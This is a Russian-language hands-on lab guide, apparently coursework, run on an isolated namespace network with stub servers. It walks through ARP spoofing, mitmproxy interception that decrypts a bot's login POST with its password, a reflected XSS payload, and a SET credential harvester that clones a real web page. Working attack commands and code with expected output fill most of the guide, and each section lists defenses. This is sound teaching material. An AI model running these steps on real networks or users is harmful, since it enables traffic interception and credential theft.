# 2. Сетевые наблюдения — как сделать лабу руками

| Роль | IP | Терминал | Кто контролирует в реальном мире |
|---|---|---|---|
| Шлюз + интернет | `10.10.0.254` | T1 | **никто** — «мир»: чужой роутер, DHCP, чужие серверы |
| Атакующий | `10.10.0.66` | T2 | **только эта машина — твоя** |
| Жертва (бот) | `10.10.0.10` | T3 | обычный клиент: бот ходит на инсту и логинится |

Вся атака выполняется на T2. T1 — имитация «мира» (в 2.2 и 2.3 он ещё играет сервер-заглушку), T3 — имитация клиента.

## Инструменты (однократно, в VM)

```sh
apt-get install -y dsniff tcpdump mitmproxy curl openssl iputils-ping iptables python3-venv libatomic1 libnss3-tools
git clone --depth 1 https://github.com/trustedsec/social-engineer-toolkit.git /opt/set
python3 -m venv /tmp/set-venv && /tmp/set-venv/bin/pip install -r /opt/set/requirements.txt
python3 -m venv /tmp/pw && /tmp/pw/bin/pip install playwright && /tmp/pw/bin/playwright install --with-deps chromium
```

## Стенд (однократно; в реальном мире сеть уже существует)

```sh
# T1: очистить старое и построить bridge + два netns
ip netns del atk 2>/dev/null; ip netns del vic 2>/dev/null; ip link del lab2br 2>/dev/null
BR=lab2br; GW=10.10.0.254
ip link add $BR type bridge; ip addr add $GW/24 dev $BR; ip link set $BR up
for N in atk vic; do ip netns add $N; done
ip link add v-atk type veth peer name b-atk
ip link set v-atk netns atk; ip link set b-atk master $BR; ip link set b-atk up
ip link add v-vic type veth peer name b-vic
ip link set v-vic netns vic; ip link set b-vic master $BR; ip link set b-vic up
ip netns exec atk ip link set lo up; ip netns exec atk ip addr add 10.10.0.66/24 dev v-atk
ip netns exec atk ip link set v-atk up; ip netns exec atk ip route add default via $GW
ip netns exec vic ip link set lo up; ip netns exec vic ip addr add 10.10.0.10/24 dev v-vic
ip netns exec vic ip link set v-vic up; ip netns exec vic ip route add default via $GW

# роутинг и NAT (в реальности это делает роутер)
sysctl -w net.ipv4.ip_forward=1
iptables -t nat -A POSTROUTING -s 10.10.0.0/24 ! -o $BR -j MASQUERADE
iptables -I FORWARD 1 -i $BR -o eth0 -s 10.10.0.0/24 -j ACCEPT
iptables -I FORWARD 2 -i eth0 -o $BR -d 10.10.0.0/24 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT

# DNS: клиенту — имитация DHCP; себе — настройка своего хоста
mkdir -p /etc/netns/atk /etc/netns/vic
echo "nameserver 1.1.1.1" > /etc/netns/atk/resolv.conf
echo "nameserver 1.1.1.1" > /etc/netns/vic/resolv.conf
```

## Терминалы

```sh
# T1 — «мир» (нужен в 2.2 и 2.3)
colima ssh -- sudo -i
# T2 — атакующий
colima ssh -- sudo ip netns exec atk bash
# T3 — жертва
colima ssh -- sudo ip netns exec vic bash
```

---

## 2.1 Отравление ARP-кеша

**T2 — вся атака:**

```sh
sysctl -w net.ipv4.ip_forward=1
arpspoof -i v-atk -t 10.10.0.10 10.10.0.254 >/dev/null 2>&1 &
arpspoof -i v-atk -t 10.10.0.254 10.10.0.10 >/dev/null 2>&1 &
tcpdump -i v-atk -n icmp
```

*Примечание: arpspoof печатает каждый отправленный пакет — `>/dev/null 2>&1` убирает спам; для отчёта пишите в файл: `>/tmp/arp.log 2>&1`. Проверка, что жив: `pgrep -a arpspoof`.*

**T3 — жертва пользуется сетью** (её пакет создаёт ARP-запрос, атакующий отвечает подделкой):

```sh
ping -c 3 10.10.0.254
ip neigh show 10.10.0.254
```

Ожидаемо: `lladdr 92:15:dd:f7:8f:11` — MAC `v-atk` (сверка в T2: `ip link show v-atk`). В T2 tcpdump: `IP 10.10.0.10 > 10.10.0.254: ICMP echo request` — трафик жертвы идёт через атакующего.

Смысл: ARP не аутентифицирован; двух `arpspoof` достаточно для двустороннего MITM; `ip_forward` пересылает пакеты. Защита: DAI, DHCP snooping, port security.

Стоп: T2 `pkill arpspoof`.

---

## 2.2 arpspoof + mitmproxy: перехват бота, ходящего на instagram, расшифрованный POST с паролем

Задание — про **бота**. Бот — это автоматизированный браузер (Chromium): он открывает `instagram.com` и сам вводит логин/пароль в форму. Машина бота настроена доверять CA mitmproxy — как корпоративный ПК с TLS-прокси, — поэтому подменённый сертификат браузер принимает без предупреждений. «Инста» — сервер-заглушка на T1 с именем `instagram.com` и формой логина: на чужой реальный сервис мы ничего не отправляем, механизм от этого не меняется.

**T1 — сервер-заглушка «instagram.com»:**

```sh
mkdir -p /tmp/lab2site
openssl req -x509 -newkey rsa:2048 -nodes \
  -keyout /tmp/lab2site/key.pem -out /tmp/lab2site/cert.pem -days 1 \
  -subj "/CN=instagram.com" \
  -addext "subjectAltName=DNS:instagram.com,DNS:www.instagram.com,IP:10.10.0.254" >/dev/null 2>&1

cat >/tmp/insta-clone.py <<'EOF'
import http.server, ssl
PAGE = """<html><body><h1>Instagram</h1>
<form method="post" action="/login">
<input name="username"><input name="password" type="password">
<button>Log in</button></form></body></html>"""
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        body = PAGE.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(body)
    def do_POST(self):
        self.rfile.read(int(self.headers.get("Content-Length", 0)))
        body = b"<html><body>Welcome back</body></html>"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a): pass
httpd = http.server.ThreadingHTTPServer(("0.0.0.0", 443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain("/tmp/lab2site/cert.pem", "/tmp/lab2site/key.pem")
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
httpd.serve_forever()
EOF
python3 /tmp/insta-clone.py
```

**T2 — логгер, отравление ARP, перехват:**

```sh
cat >/tmp/mitm-post.py <<'EOF'
from mitmproxy import http
def request(flow: http.HTTPFlow):
    if flow.request.method == "POST":
        print("MITM_POST %s %s" % (flow.request.pretty_url, flow.request.get_text()), flush=True)
EOF

sysctl -w net.ipv4.ip_forward=1
sysctl -w net.ipv4.conf.all.send_redirects=0
arpspoof -i v-atk -t 10.10.0.10 10.10.0.254 >/dev/null 2>&1 &
arpspoof -i v-atk -t 10.10.0.254 10.10.0.10 >/dev/null 2>&1 &

iptables -t nat -A PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080
mitmdump --mode transparent --listen-port 8080 --ssl-insecure -s /tmp/mitm-post.py
```

**T3 — машина бота: DNS и доверие CA** (бот — автоматизированный браузер; его машина настроена доверять CA mitmproxy, как корпоративный ПК с TLS-прокси):

```sh
mkdir -p /etc/netns/vic
printf '10.10.0.254 instagram.com\n' >/etc/netns/vic/hosts   # имитация DNS: имя ведёт к «инсте»

mkdir -p $HOME/.pki/nssdb
certutil -d sql:$HOME/.pki/nssdb -N --empty-password 2>/dev/null
certutil -d sql:$HOME/.pki/nssdb -A -t "C,," -n mitmproxy -i /root/.mitmproxy/mitmproxy-ca-cert.pem
```

**T3 — проверка кеша и подменённого сертификата** (подождать ~5 c после arpspoof):

```sh
ip neigh show 10.10.0.254
# 10.10.0.254 ... lladdr 92:15:dd:f7:8f:11   ← MAC атакующего

openssl s_client -connect 10.10.0.254:443 -servername instagram.com </dev/null 2>/dev/null \
  | openssl x509 -noout -issuer -subject
# issuer=CN = mitmproxy, O = mitmproxy   ← сертификат отмолотил mitmproxy на лету
# subject=CN = instagram.com
```

**T3 — браузер-бот открывает instagram.com и вводит логин/пароль:**

```sh
cat >/tmp/bot-login.py <<'EOF'
from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    pg = b.new_page()
    pg.goto("https://instagram.com/", timeout=30000)
    print("PAGE_OPENED title=%r" % pg.title())
    pg.fill("input[name=username]", "bot")
    pg.fill("input[name=password]", "SuperSecret123")
    pg.click("button")
    pg.wait_for_load_state()
    print("LOGGED_IN body=%r" % pg.inner_text("body")[:40])
    b.close()
EOF

env PLAYWRIGHT_BROWSERS_PATH=/home/nikitamorozov.guest/.cache/ms-playwright \
  /tmp/pw/bin/python /tmp/bot-login.py
```

Ожидаемо:

```text
PAGE_OPENED title='Instagram'
LOGGED_IN body='Welcome back'
```

**Экран T2** — расшифрованный POST с паролем:

```text
MITM_POST https://instagram.com/login username=bot&password=SuperSecret123
```

Бот вошёл, ничего не заметив: подменённый сертификат для него «валиден», ведь его машина доверяет CA mitmproxy. mitmproxy сделал это сам: свой CA он создал при первом запуске (`ls -la /root/.mitmproxy/`), при каждом соединении копирует subject настоящего сертификата и отмолотил клон, подписанный своим ключом. Оригинальный ключ Instagram не нужен — подменяется цепочка доверия.

Сравнение с настоящим сертификатом инсты (в T1, напрямую, без атаки):

```sh
openssl s_client -connect www.instagram.com:443 -servername www.instagram.com </dev/null 2>/dev/null \
  | openssl x509 -noout -issuer -subject -dates
# issuer=... DigiCert ..., notBefore=Sep ... 2026 — выпущен давно
```

Разница глазами: настоящий подписан DigiCert, подменённый — `mitmproxy`.

**Граница атаки.** Живой человек в обычном браузере так не пройдёт: instagram.com в preload-списке Chrome и Firefox, и кнопки «довериться» нет (скриншоты реального Firefox: `private/ff-instagram.png` — «You can't add an exception to visit this site»; `private/ff-httpbin.png` — у обычного сайта кнопка «Accept the Risk» есть, и невнимательная жертва продолжит). Задание про бота — и бот с доверенным CA расшифровывается полностью: TLS защищает ровно до тех пор, пока клиент не принимает чужой сертификат.

**Стоп.** T2: `Ctrl-C`, затем:

```sh
iptables -t nat -D PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080
pkill arpspoof
```

T3: `rm -f /etc/netns/vic/hosts; certutil -d sql:$HOME/.pki/nssdb -D -n mitmproxy`.
T1: `pkill -f insta-clone.py`.

---

## 2.3 XSS на странице instagram.com

XSS на реальном Instagram проводить нельзя, поэтому T1 играет роль чужого сервера (в реальности — машина Instagram в чужом дата-центре; атакующий его не контролирует).

**T1 — «сервер Instagram» с уязвимым параметром `bio`:**

*Если сервер из 2.2 ещё работает — сначала остановите его: `pkill -f insta-clone.py`.*

```sh
echo "10.10.0.254 instagram.com" >> /etc/hosts   # имитация DNS

cat >/tmp/xss-site.py <<'EOF'
import http.server, ssl
from urllib.parse import unquote
PAGE=b"<html><body><h1>Instagram</h1></body></html>"
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/profile"):
            bio = self.path.split("bio=", 1)[-1]
            body = ("<html><body><div>%s</div></body></html>" % unquote(bio)).encode()
        else:
            body = PAGE
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a): pass
httpd = http.server.ThreadingHTTPServer(("0.0.0.0", 443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain("/tmp/lab2site/cert.pem", "/tmp/lab2site/key.pem")
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
httpd.serve_forever()
EOF
python3 /tmp/xss-site.py
```

**T1, вторым запуском — браузер жертвы** (жертва открыла ссылку; Chromium ловит диалог):

```sh
cat >/tmp/xss-check.py <<'EOF'
from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    pg = b.new_page(ignore_https_errors=True)
    d = []
    pg.on("dialog", lambda x: (d.append(x.message), x.accept()))
    pg.goto("https://instagram.com/profile?bio=%3Cscript%3Ealert%281%29%3C/script%3E")
    pg.wait_for_timeout(1000)
    print("DIALOGS", d)
    b.close()
EOF
PLAYWRIGHT_BROWSERS_PATH=/home/nikitamorozov.guest/.cache/ms-playwright \
  /tmp/pw/bin/python /tmp/xss-check.py
```

Ожидаемо: `DIALOGS ['1']` — браузер жертвы исполнил `<script>alert(1)</script>`, потому что `bio` отражается в HTML без экранирования. Защита: кодирование вывода, CSP, `HttpOnly`.

Уборка (T1): `pkill -f xss-site.py`; `sed -i '\|10.10.0.254 instagram.com|d' /etc/hosts`.

---

## 2.4 setoolkit: фишинг

SET клонирует **реальный сайт из интернета** — свой сервер поднимать не нужно.

**T2 — SET:**

```sh
cd /opt/set
/tmp/set-venv/bin/python setoolkit
```

Меню:

```text
1  Social-Engineering Attacks
2  Website Attack Vectors
3  Credential Harvester Attack Method
2  Site Cloner
IP address for the POST back: 10.10.0.66
Enter the url to clone:       http://httpbin.org/forms/post
```

Дождаться: `Credential Harvester is running on port 80`.

**T3 — жертва открыла клон и заполняет форму:**

```sh
curl -sS -o /dev/null -w 'GET  -> %{http_code}\n' http://10.10.0.66/
curl -sS --http0.9 -o /dev/null -w 'POST -> %{http_code}\n' \
  -d 'custname=victim&custtel=123&custemail=victim@x.io&size=small&topping=cheese&time=12:00&comments=Hunter2!' \
  http://10.10.0.66/
```

**T2:** `Ctrl-C`, затем:

```sh
cat /opt/set/src/logs/harvester.log
```

Ожидаемо: все поля формы жертвы, в т.ч. `custemail=victim@x.io`, `comments=Hunter2!`. SET скачал чужую страницу и переписал `action` формы на хост атакующего. Защита: WebAuthn/passkeys, менеджер паролей (не заполнит чужой домен), обучение.

---

## Уборка после лабы

```sh
# T2
pkill arpspoof; pkill mitmdump; pkill -f setoolkit
iptables -t nat -D PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080 2>/dev/null
# T1
pkill -f insta-clone.py; pkill -f xss-site.py
# T3
ip neigh del 10.10.0.254 dev v-vic 2>/dev/null
# стенд целиком
ip netns del atk; ip netns del vic; ip link del lab2br
```
